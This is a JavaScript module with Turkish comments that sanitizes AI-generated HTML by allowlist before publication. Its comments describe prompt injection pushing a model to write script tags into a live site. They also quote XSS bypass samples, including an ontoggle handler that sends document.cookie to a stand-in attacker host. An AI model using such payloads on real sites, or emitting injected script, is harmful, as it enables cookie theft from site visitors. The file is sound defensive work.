/**
 * AI üretimi HTML için İZİN LİSTELİ temizleyici.
 *
 * ⚠️⚠️ TEMEL KURAL: model çıktısı GÜVENİLMEZ girdidir. "Bizim modelimiz zararlı
 *    şey üretmez" bir güvenlik kontrolü değildir; prompt injection ile beslenen
 *    bir sayfa metni modele `<script>` yazdırabilir ve o HTML müşterinin canlı
 *    sitesine basılır. Bu yüzden çıktı KARA LİSTEYLE değil İZİN LİSTESİYLE
 *    süzülüyor: listede olmayan her element ve her öznitelik DÜŞER.
 *
 * ⚠️ REGEX İLE TEMİZLEMİYORUZ. `<scr<script>ipt>`, `<img/src=x onerror=…>`,
 *    kodlanmış öznitelikler ve bozuk etiketler regex tabanlı temizleyicileri
 *    tarih boyunca geçti. Burada gerçek bir HTML ayrıştırıcı (cheerio, depoda
 *    zaten var) ağacı kuruyor; kararlar AĞAÇ üzerinde veriliyor.
 *
 * ⚠️ ELEMENT DÜŞÜNCE İÇERİĞİ DE DÜŞER (unwrap değil, remove): `<script>` ya da
 *    `<iframe>` gövdesini metin olarak sayfaya bırakmak, temizlenmiş sanılan
 *    bir çıktıya çalıştırılabilir kod sızdırmanın bilinen yoludur.
 */

import * as cheerio from 'cheerio';

/** İçerik gövdesinde izin verilen elementler. Liste bilerek DAR. */
export const ALLOWED_TAGS = new Set([
  'p', 'br', 'strong', 'b', 'em', 'i', 'u', 's',
  'h2', 'h3', 'h4', 'h5', 'h6',
  'ul', 'ol', 'li',
  'blockquote', 'figure', 'figcaption',
  'a', 'img',
  'table', 'thead', 'tbody', 'tfoot', 'tr', 'th', 'td', 'caption',
  'code', 'pre', 'span', 'div', 'hr',
]);

/** Element başına izin verilen öznitelikler. Diğer her şey düşer. */
export const ALLOWED_ATTRS = Object.freeze({
  a: ['href', 'title', 'rel', 'target'],
  img: ['src', 'alt', 'title', 'width', 'height', 'loading'],
  th: ['colspan', 'rowspan', 'scope'],
  td: ['colspan', 'rowspan'],
  '*': ['lang', 'dir'],
});

/**
 * İÇERİĞİYLE BİRLİKTE silinenler: yalnız GÜVENLİK gerekçeliler.
 *
 * ⚠️⚠️ `h1` BU LİSTEDEN ÇIKARILDI (08-17 hata düzeltmesi). Kural editoryaldi
 *    (sayfa başlığı tema tarafından basılıyor, içerikte ikinci bir h1 belge
 *    anahatını bozar) ama güvenlik listesine konmuştu. Sonuç: `h1` içindeki
 *    GÖRÜNÜR METİN içeriğiyle birlikte siliniyordu ve doğrulayıcı
 *    (`validator.js` metni `htmlToText(safeHtml)` üzerinde okuyor) sayfanın EN
 *    GÖRÜNÜR satırını hiç görmüyordu. Ölçüldü:
 *    `<h1>Sadece 49.999 TL - Kesin sonuc garantisi</h1><p>Detay.</p>` metni
 *    yalnızca "Detay." oluyor; fiyat, garanti, telefon ve yasaklı ifade
 *    denetimlerinin HİÇBİRİ o cümleyi görmüyor ve doğrulama YEŞİL geçiyordu.
 *    Editoryal kural artık DEMOTED_TAGS ile uygulanıyor: etiket h2"ye iniyor,
 *    METİN KORUNUYOR. Anahat da bozulmuyor, doğrulayıcı da kör kalmıyor.
 */
export const REMOVED_WITH_CONTENT = new Set([
  'script', 'style', 'iframe', 'object', 'embed', 'form', 'input', 'button',
  'select', 'textarea', 'link', 'meta', 'base', 'noscript', 'svg', 'math',
  'template', 'slot', 'canvas', 'audio', 'video', 'source', 'track',
]);

/**
 * EDİTORYAL indirgeme: etiket değişir, metin korunur. Güvenlik değil politika.
 * `hadUnsafeContent` bunlara BAKMAZ, yani tek başına doğrulamayı düşürmezler.
 */
export const DEMOTED_TAGS = new Map([['h1', 'h2']]);

/**
 * İZİN LİSTESİ DIŞI bir elementin üstünde görülünce GÜVENLİK sayılan
 * öznitelikler (bkz. sanitizeHtml 3. adım).
 *
 * ⚠️ Hepsi ya olay işleyicisi ya da URL/kod taşıyıcısı: `on*`, `style`,
 *    `<applet codebase>`, `<object data>`, `<frame src>`, `<form action>`,
 *    `<button formaction>`, `<video poster>`, `<body background>`,
 *    `<svg xlink:href>`. İzin verdiğimiz bir element olsaydı bunların çoğu
 *    zaten öznitelik süzgecinden GÜVENLİK gerekçesiyle düşerdi; listede
 *    olmayan bir elementin bunları taşıması için meşru bir sebep yok.
 * ⚠️ `data` TAM eşleşme: `data-*` özel alanları zararsız ve çok yaygın,
 *    onları güvenlik bulgusu saymak eski `class` hatasının aynısı olurdu.
 */
const RISKLI_OZNITELIKLER = new Set([
  'style', 'src', 'srcset', 'href', 'xlink:href', 'action', 'formaction',
  'data', 'codebase', 'archive', 'poster', 'background', 'srcdoc', 'ping',
]);

/** Bir öznitelik, izin listesi dışı elementte güvenlik bulgusu mu? */
export function riskliOznitelik(name) {
  const lower = String(name || '').toLowerCase();
  return lower.startsWith('on') || RISKLI_OZNITELIKLER.has(lower);
}

/** Güvenli URL şemaları. `javascript:`, `data:`, `vbscript:` KABUL EDİLMEZ. */
const SAFE_URL = /^(https?:\/\/|\/|#|mailto:|tel:)/i;

/** `data:` yalnız görselde ve yalnız bilinen resim türlerinde. */
const SAFE_DATA_IMAGE = /^data:image\/(png|jpe?g|gif|webp|avif);base64,[a-z0-9+/=\s]+$/i;

export const MAX_HTML_BYTES = 400_000;

/**
 * Bir öznitelik değerinin URL olarak güvenli olup olmadığı.
 *
 * ⚠️ Değer önce NORMALİZE ediliyor: baştaki boşluklar, sekme/satır sonu ve
 *    görünmez karakterler atılıyor. `java\tscript:alert(1)` tarayıcıda çalışır
 *    ama ham karşılaştırmada `javascript:` ile eşleşmez.
 */
export function isSafeUrl(value, { allowDataImage = false } = {}) {
  if (typeof value !== 'string') return false;
  const normalized = value
    .replace(/[\u0000-\u0020\u200B-\u200D\uFEFF]/g, '')
    .trim();
  if (!normalized) return false;
  if (allowDataImage && SAFE_DATA_IMAGE.test(normalized)) return true;
  return SAFE_URL.test(normalized);
}

/**
 * HTML"i izin listesine göre temizler.
 *
 * @returns {{ html:string, removed:Array<{type:string, detail:string}>, truncated:boolean }}
 *   `removed` denetim izidir: kullanıcıya "şunu kaldırdık" diyebilmek için.
 */
export function sanitizeHtml(input) {
  const raw = typeof input === 'string' ? input : '';
  const removed = [];
  let truncated = false;

  let working = raw;
  if (Buffer.byteLength(working) > MAX_HTML_BYTES) {
    working = working.slice(0, MAX_HTML_BYTES);
    truncated = true;
    removed.push({ type: 'truncated', detail: `İçerik ${MAX_HTML_BYTES} bayta kırpıldı.` });
  }

  const $ = cheerio.load(working, null, false);

  // 1) Tehlikeli elementler İÇERİĞİYLE birlikte silinir.
  for (const tag of REMOVED_WITH_CONTENT) {
    $(tag).each((_, el) => {
      removed.push({ type: 'element', reason: 'security', detail: tag });
    });
    $(tag).remove();
  }

  // 1b) Editoryal indirgeme: etiket iner, METİN KORUNUR (bkz. DEMOTED_TAGS).
  for (const [kaynak, hedef] of DEMOTED_TAGS) {
    $(kaynak).each((_, el) => {
      const yeni = $(`<${hedef}></${hedef}>`);
      yeni.append($(el).contents());
      $(el).replaceWith(yeni);
      removed.push({ type: 'demoted', reason: 'policy', detail: `${kaynak}->${hedef}` });
    });
  }

  // 2) Yorumlar silinir (koşullu yorumlar ve gizli yük taşıyabilir).
  // ⚠️ KÖKTEN başlayan ÖZYİNELİ tarama şart: `$('*').contents()` yalnız bir
  //    ELEMENTİN çocuklarını gezer, yani en üst seviyedeki (hiçbir elementin
  //    içinde olmayan) yorumları GÖRMEZ. Bu depoda testle ölçüldü.
  const dropComments = (nodes) => {
    nodes.each((_, node) => {
      if (node.type === 'comment') { $(node).remove(); return; }
      if (node.children && node.children.length) dropComments($(node).contents());
    });
  };
  dropComments($.root().contents());

  // 3) İzin listesinde OLMAYAN elementler açılır (içerik korunur, etiket düşer).
  //    Kök seviyeden başlayıp derinlere inen tek bir tur yetmiyor: açılan bir
  //    elementin çocuğu da izinsiz olabilir. Değişiklik kalmayana dek dönüyoruz.
  for (let pass = 0; pass < 8; pass += 1) {
    let changed = false;
    $('*').each((_, el) => {
      const tag = (el.tagName || '').toLowerCase();
      if (!tag || ALLOWED_TAGS.has(tag)) return;

      /* ⚠️⚠️ ÖZNİTELİKLER ELEMENT AÇILMADAN ÖNCE TARANIYOR (08-19 düzeltmesi).
         Eskiden bu döngü elementi doğrudan açıyordu; element gidince üstündeki
         `on*` özniteliği de onunla birlikte yok oluyor ve 4. adımdaki
         `security` etiketli süzgece HİÇ ULAŞMIYORDU. Geriye yalnız
         `{type:'unwrapped', reason:'policy'}` kalıyor, `hadUnsafeContent` de
         yalnız `security` saydığı için `false` dönüyordu. Ölçüldü:
           <details open ontoggle="fetch('https://saldirgan.example/?c='+document.cookie)">Detay</details>
         → passed:true, issues:[]. `<marquee onstart=…>` ve `<applet onload=…>`
         de aynı. Zincirin devamı asıl zararı veriyordu: validationRunner
         düzeltmeyi yalnız `!passed` iken çalıştırdığı için HAM gövde saklanıp
         manualConnector tarafından bayt bayt dışa aktarılıyordu.
         ⚠️ Yalnız RİSKLİ öznitelikler kaydediliyor; `<section class="x">`in
            `class`ını da yazsaydık kullanıcıya gösterilen "şunu kaldırdık"
            listesi gürültüye boğulur ve 08-17'de kapatılan yanlış alarm
            sınıfı geri gelirdi. */
      for (const attr of Object.keys(el.attribs || {})) {
        if (!riskliOznitelik(attr)) continue;
        removed.push({ type: 'attribute', reason: 'security', detail: `${tag}[${attr}]` });
      }

      removed.push({ type: 'unwrapped', reason: 'policy', detail: tag });
      $(el).replaceWith($(el).contents());
      changed = true;
    });
    if (!changed) break;
  }

  // 4) Öznitelik süzgeci.
  $('*').each((_, el) => {
    const tag = (el.tagName || '').toLowerCase();
    const allowed = new Set([...(ALLOWED_ATTRS[tag] || []), ...ALLOWED_ATTRS['*']]);
    for (const attr of Object.keys(el.attribs || {})) {
      const lower = attr.toLowerCase();

      // `on*` işleyicileri ve `style` her koşulda düşer (style: CSS ile veri
      // sızdırma ve tıklama-kaçırma yüzeyi).
      /* ⚠️⚠️ GÜVENLİK ile POLİTİKA AYRILDI (08-17). Eskiden her öznitelik
         düşüşü "güvenli olmayan işaretleme" sayılıyordu: `<p class="lead">`
         bile bloklayıcı `HTML_UNSAFE_CONTENT` üretiyordu. Bu, elle yapıştırılan
         HEMEN HER gövdeyi "düzelt ve doğrula" yoluna sokuyor ve o yolun kendi
         hatasını (düzeltilmiş içeriğin kaydedilmemesi) her seferinde
         tetikliyordu. `on*` ve `style` gerçek saldırı yüzeyi; izin listesinde
         olmayan düz bir öznitelik değil. */
      if (lower.startsWith('on') || lower === 'style' || !allowed.has(lower)) {
        const gerekce = lower.startsWith('on') || lower === 'style' ? 'security' : 'policy';
        removed.push({ type: 'attribute', reason: gerekce, detail: `${tag}[${attr}]` });
        $(el).removeAttr(attr);
        continue;
      }

      const value = el.attribs[attr];
      if ((tag === 'a' && lower === 'href') || (tag === 'img' && lower === 'src')) {
        if (!isSafeUrl(value, { allowDataImage: tag === 'img' })) {
          removed.push({ type: 'unsafe-url', reason: 'security', detail: `${tag}[${attr}]` });
          $(el).removeAttr(attr);
        }
      }
    }

    // Dış bağlantı hijyeni: target="_blank" olan bağlantıya rel eklenir
    // (tab-nabbing). Bu bir TEMİZLİK değil, sertleştirme.
    if (tag === 'a' && (el.attribs?.target || '').toLowerCase() === '_blank') {
      const rel = new Set(String(el.attribs.rel || '').split(/\s+/).filter(Boolean));
      rel.add('noopener');
      rel.add('noreferrer');
      $(el).attr('rel', [...rel].join(' '));
    }

    // href"i düşmüş bağlantı artık bağlantı değil: etiketi aç, metni koru.
    if (tag === 'a' && !el.attribs?.href) {
      $(el).replaceWith($(el).contents());
    }
    // src"si düşmüş görsel hiçbir şey göstermez: tamamen kaldır.
    if (tag === 'img' && !el.attribs?.src) {
      $(el).remove();
    }
  });

  return { html: $.html().trim(), removed, truncated };
}

/** Metin çıkarırken çevresine BOŞLUK konması gereken elementler. */
const BLOCK_TAGS = new Set([
  'p', 'h2', 'h3', 'h4', 'h5', 'h6', 'li', 'ul', 'ol', 'div', 'br', 'hr',
  'table', 'thead', 'tbody', 'tfoot', 'tr', 'th', 'td', 'caption',
  'blockquote', 'figure', 'figcaption', 'pre',
]);

/**
 * Görünür metin — doğrulama BU metin üzerinde çalışır, işaretleme üzerinde değil.
 *
 * ⚠️⚠️ BLOK ELEMENTLER AYIRICI ÜRETİR. Ham `.text()` kullansaydık
 *    `<td>İstanbul</td><td>2020</td>` → "İstanbul2020" olurdu; telefon, fiyat ve
 *    yıl çıkarıcıları böyle birleşmiş bir dizide YANLIŞ eşleşme üretir ya da
 *    gerçek bir ihlali kaçırır. Marka doğrulaması bu metne dayandığı için
 *    ayırıcı bir kozmetik değil, doğruluk şartı.
 */
export function htmlToText(input) {
  const { html } = sanitizeHtml(input);
  const $ = cheerio.load(html, null, false);

  const parts = [];
  const walk = (nodes) => {
    nodes.each((_, node) => {
      if (node.type === 'text') {
        parts.push(node.data || '');
        return;
      }
      const tag = (node.tagName || '').toLowerCase();
      const isBlock = BLOCK_TAGS.has(tag);
      if (isBlock) parts.push(' ');
      if (node.children && node.children.length) walk($(node).contents());
      if (isBlock) parts.push(' ');
    });
  };
  walk($.root().contents());

  return parts.join('').replace(/\s+/g, ' ').trim();
}

/**
 * Temizlik sırasında GÜVENLİK gerekçesiyle bir şey düştü mü?
 *
 * ⚠️⚠️ YALNIZ `reason: 'security'` (08-17 düzeltmesi). Eskiden her `attribute`
 *    düşüşü de sayılıyordu, yani `<p class="lead">` gibi tamamen zararsız bir
 *    işaretleme bloklayıcı bulgu üretiyordu. Kullanıcıya yanlış bilgi vermenin
 *    ötesinde asıl zararı şuydu: elle yapıştırılan neredeyse her gövdeyi
 *    "otomatik düzelt" yoluna sokuyordu.
 * ⚠️ Gerekçesiz eski kayıtlar (reason alanı olmayan) güvenlik sayılıyor:
 *    belirsizlikte KAPALI tarafa düşmek doğru varsayılan.
 */
export function hadUnsafeContent(removed = []) {
  return removed.some((r) => {
    if (r.reason) return r.reason === 'security';
    return r.type === 'element' || r.type === 'unsafe-url';
  });
}

export default {
  ALLOWED_TAGS,
  ALLOWED_ATTRS,
  REMOVED_WITH_CONTENT,
  DEMOTED_TAGS,
  MAX_HTML_BYTES,
  riskliOznitelik,
  isSafeUrl,
  sanitizeHtml,
  htmlToText,
  hadUnsafeContent,
};
